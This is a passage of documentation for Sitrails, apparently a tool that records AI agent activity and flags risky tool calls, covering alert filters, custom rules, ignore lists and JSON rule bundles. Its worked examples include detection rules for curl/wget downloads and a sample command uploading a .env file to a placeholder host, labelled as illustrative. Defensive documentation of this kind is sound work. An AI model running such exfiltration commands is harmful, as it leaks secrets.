certify authorization. Contents, symlinks, installation, persistence, manipulation
and host compromise are not verified. Missing or discarded history prevents a match.

This is not a rootkit scanner. Direct downloads into startup paths, arbitrary
file-edit tools, `install`/`tee`, redirections, archives, Windows persistence,
kernel-module operations and security-control tampering are outside this slice.
No host sensor, execution, forwarding or extra benign retention was added.

Download-to-shell findings cover a recognized curl/wget command directly piped
to a shell reading its program from stdin. Supported `env`/`command` wrappers and
stdin/output redirections are considered. A shell's `-c` command or script-file
operand does not by itself execute piped stdin. Unrelated commands separated by
`;`, `&&`, or a newline are not treated as that pipeline; heredocs are unsupported.

The same rule also correlates a recorded HTTP(S) download to an explicit absolute
ASCII file path with a later shell invocation of exactly that file, within ten
minutes in the same Trail, source type, and source instance. It examines at most
64 preceding retained tool observations. Supported late download payload recovery
rechecks at most 64 following tool observations; longer histories can hide matches.
The explanation names the earlier event UUID, and the finding links to the later
shell event. Relative paths, environment expansion, arbitrary wrappers, ambiguous
commands, and inferred working directories are not supported for this sequence.

Sequence checks reconstruct saved evidence across restarts. Temporary evidence is
available only until eviction or shutdown; older threat-only recordings may lack
the benign prerequisite. Missing antecedent objects or payloads prevent a match.
No extra benign history is retained just to enable this rule. These checks do not
prove that the file remained unchanged, was executed successfully, or was malicious.
They are bounded patterns, not a shell interpreter or data-flow engine; legitimate
installers can match and indirect execution can evade them. Commands are never
executed or blocked by these checks.

Supported sensitive-copy payload recovery also rechecks at most 64 following
candidate tool observations. Ordinary late arrival of an antecedent after its
target was scanned does not guarantee an immediate recheck. A separate behavior
scan revision queues a bounded replay of retained history for the new staging
rule without rewriting evidence or historical review decisions. Behavior scan
revision 2 also queues retained-history replay for startup-placement correlation;
recovered download payloads recheck bounded future startup-copy candidates.

Tool definitions supplied by an OTLP source can be retained as sanitized
`tool.declared` evidence. This is not complete MCP transport capture, a trusted
server inventory, definition-to-call linking, or a definition-drift detector.

See [agent threat research](AGENT_THREAT_RESEARCH.md) for source evidence,
synthetic measurements, missing telemetry and the proposed layered roadmap.

## Find the alerts you need

1. Open **Alerts** from the sidebar or application-section selector.
2. Set a time window if you want to limit findings to a particular period.
   For example, select **24h** for recent activity. Time filtering uses the
   supporting event's timestamp, not the time the scanner discovered it.
3. Choose any combination of **Severity**, **Minimum confidence**, **Category**, **Status**, and **Source**.
   All selected filters must match. These are display filters, not saved rules.
4. Select **Open evidence** on a finding to inspect its supporting Trail and event.

Findings show a concise one-line summary; long custom-rule summaries are capped
at 160 characters and visually truncated to fit. Expand **Alert details** for the
complete explanation, supporting event, Trail name, and sanitized
payload directly in Alerts. Rule and evidence IDs have labelled, selectable
fields with copy buttons. Details stay expanded across automatic refreshes;
use the heading or **Collapse details** to close them deliberately.

Secret-context findings also show **Captured secret** directly below **Evidence**
and above **Sanitized recorded payload**. This quick view lists retained provider
hints, masked values, and copyable SHA-256 fingerprints without searching a large
payload. Older evidence without retained identifiers shows an explicit unavailable
message instead of attempting to recover the original secret.

For example, to review recent potential uploads, choose **24h**, severity
**High**, category **Potential exfiltration**, and status **Open**. Leave Source
at **All sources** unless you want one capture source.

Alerts initially shows **Open** findings. Change Status to **All statuses** when
looking for a finding you acknowledged, resolved, or suppressed. Use the arrows
below the findings to move between pages.

Check scan coverage and recording health before interpreting an empty result.
Pending events have not been evaluated yet. Unavailable argument observations
can include missing payloads, unsupported formats, or oversized arguments.
Coverage counts are global scan observations, not counts for your current filters
or proof that every action was captured.

## Create your first rule

This example flags recorded commands that mention common download tools.

1. In Alerts, find **Alert rules** on the right. On mobile, select the **Rules** tab.
2. Select **+**, whose tooltip is **New rule**.
3. Keep the generated Rule ID, or enter `custom-network-download`.
4. Enter the name **Review network downloads**.
5. Enter the description **A recorded command references a downloader; review the destination and intent.**
6. Set Severity to **Medium**, Category to **Risky execution**, and leave Enabled checked.
7. In the first condition, choose Field **Command** and Match **Contains any**.
8. Under **Values (one per line)**, enter:

   ```text
   curl
   wget
   ```

9. Select **Save rule**.

The rule appears in the library and queues existing evidence for rescanning.
Use Refresh and watch the pending-event count while the bounded scan catches up.
You do not need to run a download to create or enable this rule.

This intentionally broad rule also matches `wget --version` and `echo wget`.
Those findings are not necessarily threats. Start with a broad review rule when
learning, then narrow it based on the evidence your own sources capture.

## Understand conditions

### Choose the right field

| Editor field | JSON field | What is searched |
| --- | --- | --- |
| Command | `command` | A supported tool's `command` or `cmd` argument |
| File path | `path` | A supported `filePath`, `file_path`, or `path` argument |
| Tool name | `tool` | The recorded tool name, falling back to the actor name |
| Secret pattern (ignores only) | `secret_pattern` | A recognized example or fingerprint fragment, not the whole event |

A File path condition does not extract filenames from a shell command. For
example, a tool payload containing `command: "cat confidential/report.txt"`
does not provide a separate path field. Use a Command condition for that source.

Rules only evaluate supported tool events with available, recognized argument
fields. A tool name alone in metadata does not bypass this requirement.
Ordinary messages, model prose, and tool output are not searched by custom rules.

### Combine values and conditions

- **Contains any:** at least one value appears in the selected field.
- **Contains all:** every value appears in that same field, in any order.
- **Multiple conditions:** every condition must match the same recorded event.

Matching ignores capitalization and uses literal substrings. `CURL` matches
`curl`; `curl` also matches text inside a longer string such as `mycurlwrapper`.
Values are not whole words or executable names. Spaces inside a value matter.
The editor trims spaces at the start and end of each value.

Enter one value per line, without surrounding quotes. A line containing
`curl,wget` searches for that literal comma-separated text, not either tool.
`*.env` is a literal substring, not a wildcard. There is no regex, script
execution, or nested condition grouping. **Token prefix** is a
separate case-sensitive operator: enter each shell token on its own line.
It requires the Command field and rejects compound commands, redirects,
newlines, backticks, and command substitution rather than interpreting them.

## Ignore lists

### Add an ignore from an alert

Select **Add rule to ignore list** on a finding to open a new, prefilled ignore
entry. Tool findings use their recorded path or command, scoped to the finding's
rule. Review the values and scope before selecting **Save ignore entry**.
Nothing is saved on cancel, and the alert's review status is not changed.

For secret findings, choose the **Flagged value** when multiple candidates are
available. The entry uses **Plain text** matching of the original captured
value, not its masked display. The value is visible in the ignore list and saved
locally and in rule exports, even if it is a credential. Originals must still be
available in the running recorder's session cache; historical or expired originals
cannot be recovered from masked evidence. Values must be 3-200 characters; long
or unavailable values and tool arguments require a manually chosen ignore instead.

Literal ignores continue working after restart and JSON reimport. Matching
is case sensitive by default, applies before redaction, and does not exempt other
values in the same event. They affect newly captured observations; an original
value cannot be retroactively matched against redacted history. Existing alerts
and review decisions are retained. Treat fingerprints as potentially sensitive
comparison data, especially for short or easily guessed values.

For assignments such as `Token: example-value` or `password="example-value"`,
an ignore matching the complete captured value does not need the field name,
separator, or surrounding quote delimiters. Full-assignment patterns still work.
Partial-value or field-name-only matches do not suppress a candidate. The same
value-span matching applies to contextual key assignments and signature parameters.
Structured fields containing only supported authorization headers preserve each
credential occurrence's ignore coverage; a neighboring credential, uncovered repeat,
or unexpected extra field text remains eligible for alerts. Other sensitive-field
strings continue to require conservative coverage of the field value.

These corrections apply to new captures. Older findings without matching
capture-time coverage remain historical evidence and may still show **Alert
candidate**; the corrected matcher cannot reconstruct erased originals or alter
past review decisions.

### Manage the ignore list

Select the **Ignore lists** heading to collapse or expand the list. Its count
shows enabled entries and the total. Each text entry shows its editable matched
text, matching mode, case sensitivity, and input/output scope.

Under **Alerts > Rules > Ignore lists**, select **+ New ignore entry**. Give
the entry a name and keep **Match type: Text pattern**. **Apply to** defaults to
**Both (context and output)**, so one entry covers incoming and returned text.
Choose **Input / model context** or **Model / tool output** only when a narrower
scope is needed, then type the exact benign text in
**Matched text**, for example `GITHUB_TOKEN= gh`. **Plain text** treats every
character literally; quotes or backticks matter only when you include them.
Use the **Case sensitive** checkbox to control capitalization. The generated
entry ID is under **Advanced** and normally does not need changing.

Paste an example in **Test text (not saved)** and select **Test pattern** before
saving. The preview shows text matches, ignored secret signals, remaining secret
signals, and a redacted copy of the sample. A phrase that merely appears beside
a credential does not suppress it: the pattern must cover the complete secret
match. Multiple overlapping ignores cannot count the same covered signal twice.
Signals are redaction classifications, not a verified count of credentials.
Signal counts and the alert outcome follow the saved experimental secret-detection
setting; redaction of the sample is independent of that setting.
Changing a draft clears its old preview. Sample text is not saved or exported.

**Regular expression (advanced)** supports bounded RE2 syntax for variable text.
Lookarounds, backreferences, and expressions matching empty text are rejected.
Keep patterns narrow; a broad expression can deliberately cover multiple secrets.
Literal and regular-expression patterns are saved locally and exported as plain
text. Literal patterns can contain credentials; protect the local rule library
and exports accordingly. Known credential formats are rejected in regular
expressions, but that is not a guarantee of harmlessness. **SHA-256 fingerprint**
mode accepts only a 64-character lowercase hexadecimal digest with case
sensitivity enabled. Its preview counts distinct matched candidate values,
rather than occurrences.

Two editable defaults cover both input/context and output:
**GitHub CLI empty-token example** and **GitHub
authentication fingerprint**. They appear in this list, can be renamed, edited,
disabled, exported, or deleted, and are installed only once. Deleting an entry
does not recreate it on restart. Existing libraries and disabled entries are
preserved; defaults are added only where the library's count/size limits permit.

The GitHub CLI default is ordinary plain text, `GITHUB_TOKEN= gh`, not a hidden
named classifier. The fingerprint default is an editable expression matching
`gh.auth.fingerprint="token:` followed by 8-128 hexadecimal characters. Defaults
apply to individual fragments, including ordinary messages and output without
tool arguments. Existing single-pattern entries are upgraded in place, retaining
their names and enabled state. Deleted entries are not restored. Older imported
condition bundles remain supported as legacy tool-condition entries. Matching
stock context/output pairs are combined into one entry when their names,
patterns, and enabled states agree. Customized or partially deleted pairs remain
unchanged so an upgrade does not broaden an existing exception.

For a command-based exception instead, choose **Match type: Tool arguments**,
select **Secret pattern in recorded output**, Field **Command**, and Match
**Token prefix**. Enter:

```text
GITHUB_TOKEN=
gh
```

This matches `GITHUB_TOKEN= gh <arguments>` using exact leading shell tokens,
not a global exemption for `gh`. A populated token assignment, `gh-wrapper`,
different capitalization, or a chained command does not match. The original
false positive from treating `gh` as the value of an empty shell assignment is
also fixed; that specific benign command does not require an ignore entry.
Inline backtick-quoted examples such as `GITHUB_TOKEN= gh <arguments>` in
documentation or recorded messages stay masked. Their alert exception is now
controlled by the editable **GitHub CLI empty-token example** entries. Disabling
or deleting the applicable entry makes these fragments eligible for medium
confidence secret findings. Empty assignments in actual shell command fields
remain parsed as empty assignments, not credentials. The example pattern does
not cover populated token assignments, other executables, or neighboring
credentials, and does not remove historical alerts.

The marker `gh.auth.fingerprint="token:` followed by an 8-128 character hex
fingerprint is also classified as fingerprint metadata rather than a credential
assignment. Its value stays masked and does not create a secret identifier.
The editable **GitHub authentication fingerprint** entries control whether it
creates an alert. Disabling or deleting the applicable entry makes it eligible
for a medium confidence finding. This is a fragment-level exception, not an
exemption for the whole event: adjacent credentials and recognized key formats still alert.
Unexpected values or a bare `token:` assignment do not get this exception.
The marker can be entered literally in a **Contains any** command condition when
you deliberately want a broader command-based ignore; no regex escaping is needed.

An argument-based ignore skips **all findings from the selected rule for that matching event**,
including otherwise genuine matches in its output. Keep entries narrow. It
does not disable other rules, remove redaction, unmask values, change review
decisions, or erase old findings. Broad substring ignores can hide unrelated
activity in the same event; prefer token prefixes for command exceptions.

Argument-based ignores require recognized, bounded tool argument fields. Missing or oversized
arguments, ordinary messages, and unstructured model/tool output alone do not
qualify for an exception. Conditions inspect sanitized arguments; secrets must
never be entered in ignore values. Redaction can prevent a condition matching.

Use the checkbox to disable an entry, the pencil to edit it, and the delete
button to remove it. Saving queues retained evidence for a bounded rescan;
existing findings remain unchanged. Disabling/removing an ignore can reveal
previously skipped findings only where the evidence remains available. Temporary
observations cannot be reconstructed after eviction or shutdown; historical
threat-only recordings may already lack benign observations. Text patterns are evaluated before redaction on newly captured
text fields, not across unrelated fields. Content-free coverage receipts let a
disabled or deleted pattern reveal previously ignored signals on retained events.
Changing matched text creates a different receipt identity; a new pattern cannot
retroactively match original text that was already erased by redaction. Older
records without those receipts cannot be reclassified from redacted text alone.
Existing alerts and review decisions remain unchanged. Deleting a custom rule
also removes entries targeting that rule.

Ignore definitions are saved locally with the rule library, survive restarts
and evidence purge, and are included in import/export. For example:

```json
{
  "schema_version": 1,
  "rules": [],
  "ignores": [{
    "id": "ignore-documentation-example",
    "name": "Documentation token example",
    "rule_id": "secret-in-both",
    "enabled": true,
    "conditions": [],
    "pattern": {
      "text": "token: documentation",
      "mode": "literal",
      "case_sensitive": true
    }
  }]
}
```

The API accepts additions in `POST /api/alert-rules` bundles. To replace or clear
the ignore list without changing detection rules, send a bundle with `rules: []`
and the complete desired `ignores` array to `PUT /api/alert-rule-ignores`.
Unknown rule targets and duplicate ignore IDs are rejected. Recognized secrets
are accepted in literal ignore patterns but rejected in other definitions.
Text patterns default to `rule_id: "secret-in-both"` when omitted; tool-argument
entries still require a specific detection rule.
For an unsaved preview, send `{"entry": <ignore entry>, "sample": "example text"}`
to `POST /api/alert-pattern-preview`. It returns redacted text and signal counts
without writing evidence. Preview samples are limited to 8,192 characters and
request bodies to 64 KiB. At most 256 matches per pattern and 256 receipt groups
are evaluated; exceeding coverage limits leaves uncovered signals alertable.

### Name and classify findings carefully

Use a name that describes the observation, such as **Review curl upload requests**,
instead of **Credentials stolen**. Explain why a reviewer should inspect the event
without asserting an outcome the evidence cannot establish.

Choose **Medium** for signals needing context and **High** for potentially serious
activity deserving prompt review. Severity is potential impact, not certainty.
Custom findings currently carry medium heuristic confidence independently of
their selected severity. A category organizes findings; it does not add hidden
matching behavior.

## Worked examples

The command strings below are illustrative text, not instructions to execute.
Never test a rule by uploading credentials or performing a destructive action.

### 1. Review downloader mentions

Use the first-rule recipe above: Command **Contains any** `curl`, `wget`.

| Recorded command | Matches? | Why |
| --- | --- | --- |
| `wget https://example.invalid/package` | Yes | Contains `wget` |
| `CURL --version` | Yes | Matching ignores capitalization |
| `echo wget` | Yes | Custom rules match text, not shell execution semantics |
| `python -m pytest` | No | Contains neither value |

### 2. Review private project paths

Set name **Review private project paths**, severity **Medium**, and category
**Sensitive access**. Add one File path **Contains any** condition with these
values on separate lines:

```text
.private/
confidential/
```

| Recorded file-path argument | Matches? |
| --- | --- |
| `/workspace/.private/settings.json` | Yes |
| `/workspace/confidential/report.txt` | Yes |
| `/workspace/public/report.txt` | No |

This matches path references, not verified reads. It does not cover a shell
command that mentions the same path without a separate file-path argument.
Use separators appropriate to the paths your source records; `/` and `\` are
different literal characters.

### 3. Review a specific upload pattern

Set name **Review curl upload requests**, severity **High**, and category
**Potential exfiltration**. Add these two conditions:

| Field | Match | Values, one per line |
| --- | --- | --- |
| Command | Contains all | `curl`, `--upload-file`, `.env` |
| Tool name | Contains any | `terminal`, `shell` |

Both conditions must match the same event. For a recorded tool named
`run_in_terminal`:

| Recorded command | Matches? |
| --- | --- |
| `curl --upload-file .env https://example.invalid/upload` | Yes |
| `curl https://example.invalid/status` | No |
| `curl -T .env https://example.invalid/upload` | No: the long option is absent |

This custom rule does not verify upload syntax or require a destination. It can
also match quoted examples and `.env.example`. The built-in potential-upload
rule has additional checks; selecting its category does not copy those checks.
For stronger coverage, use custom review rules alongside the built-ins.

## Import and export rules

### Import a bundle

1. Select the upward-arrow **Import rules** button in the rule library.
2. Choose a JSON rule bundle. Imports are local; Sitrails does not fetch rule URLs.
3. Review the listed rule names and IDs. This preview is not a successful
   validation or an installation.
4. Select **Replace library** to validate and apply the bundle atomically.

JSON import replaces the custom rules, built-in overrides, and ignore list.
Export first, edit the desired definitions, and import that complete document to
keep everything else. Existing IDs are updated rather than duplicated. Omitted
custom rules and ignores are removed; omitted built-in definitions revert to
their shipped defaults. An omitted or empty `ignores` array clears the ignore
list. Duplicate IDs within a bundle or any invalid definition reject the entire
import without changing the saved library. Existing findings and review decisions
are retained. The API's `PUT /api/alert-rules` performs this replacement;
`POST /api/alert-rules` still adds new definitions and rejects existing IDs.

All sixteen built-ins are exported with `"detector": "builtin"` and an initially
empty `conditions` array. Keep their IDs and detector unchanged. Their name,
description, category, severity setting, and enabled state can be edited. Optional
tool conditions narrow built-in matches; all must match available tool arguments.
They do not replace the specialized built-in detector or configure its internal
recognizers. Secret-rule severity retains its evidence-dependent tier when its
default setting is unchanged. Custom rules use `"detector": "conditions"` (also
the default when omitted) and require at least one condition.

The bundle below replaces the custom library with all three worked examples,
restores built-in defaults, and clears ignores. To keep existing definitions,
copy these examples into a full export instead of importing this example alone.

```json
{
  "schema_version": 1,
  "rules": [
    {
      "id": "custom-network-download",
      "name": "Review network downloads",
      "description": "A recorded command references a downloader; review the destination and intent.",
      "category": "execution",
      "severity": "medium",
      "enabled": true,
      "conditions": [
        {"field": "command", "operator": "contains_any", "values": ["curl", "wget"]}
      ]
    },
    {
      "id": "custom-private-project-path",
      "name": "Review private project paths",
      "description": "A tool argument references a private project path; authorization and access are not verified.",
      "category": "sensitive_access",
      "severity": "medium",
      "enabled": true,
      "conditions": [
        {"field": "path", "operator": "contains_any", "values": [".private/", "confidential/"]}
      ]
    },
    {
      "id": "custom-curl-upload-review",
      "name": "Review curl upload requests",
      "description": "Recorded terminal arguments contain an upload-related pattern; execution and delivery are not verified.",
      "category": "exfiltration",
      "severity": "high",
      "enabled": true,
      "conditions": [
        {"field": "command", "operator": "contains_all", "values": ["curl", "--upload-file", ".env"]},
        {"field": "tool", "operator": "contains_any", "values": ["terminal", "shell"]}
      ]
    }
  ]
}
```

### Export your library

Select the downward-arrow **Export all rules and ignores** button. The downloaded
bundle contains all sixteen built-ins, custom definitions, and current ignore
entries, including disabled entries. A fresh library exports sixteen rules and two
default ignores. Runtime-only `builtin` and `version` fields are omitted so the
document can be edited and reimported directly. Captured events, review decisions,
and Trail suppressions are not exported. Outbound-origin policy and HTTP-tool
mapping preferences are not exported either. Review definitions for sensitive project
information before sharing; never put real keys, passwords, or tokens in match
values.

### Limits and IDs

| Item | Limit |
| --- | --- |
| Saved library | 100 custom rules and 100 ignore entries; compact definitions and built-in overrides at most 128 KiB; unchanged built-ins do not consume override storage |
| Import file | 1 MiB to accommodate built-ins and JSON formatting; saved definitions still obey the 128 KiB limit; up to 100 custom rules, all sixteen built-ins (up to 116 entries), and 100 ignores; empty bundles reset the library |
| Conditions per rule | 1-10 for custom rules; 0-10 additional filters for built-ins |
| Values per condition | 1-20 |
| Length per match value | 1-200 characters, not blank |
| Matched text | 3-200 characters for literal/RE2; exactly 64 lowercase hex characters for SHA-256 |
| Rule name / description | 120 / 1,000 characters, not blank |

Custom IDs start with `custom-`, followed by 1-64 lowercase letters, digits, or
hyphens; the first character after the prefix must be a letter or digit. IDs are
unique and cannot be changed in the editor after creation. Unknown properties,
unsupported operators, invalid categories, and recognized secrets outside literal
ignore patterns are rejected.
Ignore IDs use the same suffix rules with the `ignore-` prefix. Ignore names
are limited to 120 nonblank characters; condition/value limits are identical.

## Review and maintain rules

- **Acknowledge** means the finding has been seen; **Resolved** records your
  review decision. Neither changes the supporting evidence or makes a system safe.
- **Suppress rule in this Trail** applies to that rule's current and future
  findings within one Trail, not every Trail. Find it with Status **Suppressed**
  and select **Unsuppress rule in this Trail** to undo. The previous review status
  is retained underneath suppression.
- Use the pencil to edit any rule and its checkbox to enable or disable it.
  Custom rules also have a delete button; built-ins can be disabled but not deleted.
- Saving, importing, editing, or toggling rules resets scan progress for
  historical evaluation. Unchanged findings are deduplicated. Changed definitions
  can produce a new rule revision and additional findings for the same event.
- Disabling or deleting a rule does not delete or resolve previous findings.
  Rule definitions survive restarts and evidence purge; evidence purge removes
  findings and suppressions, not your custom library.

With the recorder stopped, `sitrails reset-alerts --confirm` permanently deletes
local alerts, their review decisions, and Trail-scoped suppressions. It preserves
recorded evidence, patterns, ignores, and the scan cursor. New captures and
explicit rescans or rule changes may recreate findings, so this is not a
guaranteed permanent clean state. It has no effect on S3.

## Troubleshooting

| Symptom | What to check |
| --- | --- |
| No finding appears | Rule enabled? Correct field? Every condition matches? Event captured with available arguments? Scan pending? Display filters excluding it? |
| A rule matches harmless activity | Inspect the exact recorded arguments. Literal matches include quotes, longer words, and sample paths. Narrow values or add a condition. |
| A File path rule misses a shell command | Paths inside Command are not extracted into the File path field. |
| An imported bundle is rejected | Check schema version, duplicate IDs, supported properties, limits, and whether recognized secrets appear in definitions. |
| Old findings remain after an edit | Findings preserve earlier rule revisions. Review them rather than expecting edits to rewrite history. |
| Re-enabling produces no new duplicate | The same event, rule ID, and definition revision produce the same finding identity. |

For a low-risk check, compare your conditions against already recorded benign
events and inspect their arguments through **Open evidence**. There is currently
no dedicated rule-simulation button. Do not run dangerous commands just to create
a matching event.

For the security boundaries and known detection gaps, see the
[security model](SECURITY.md#threat-alerts).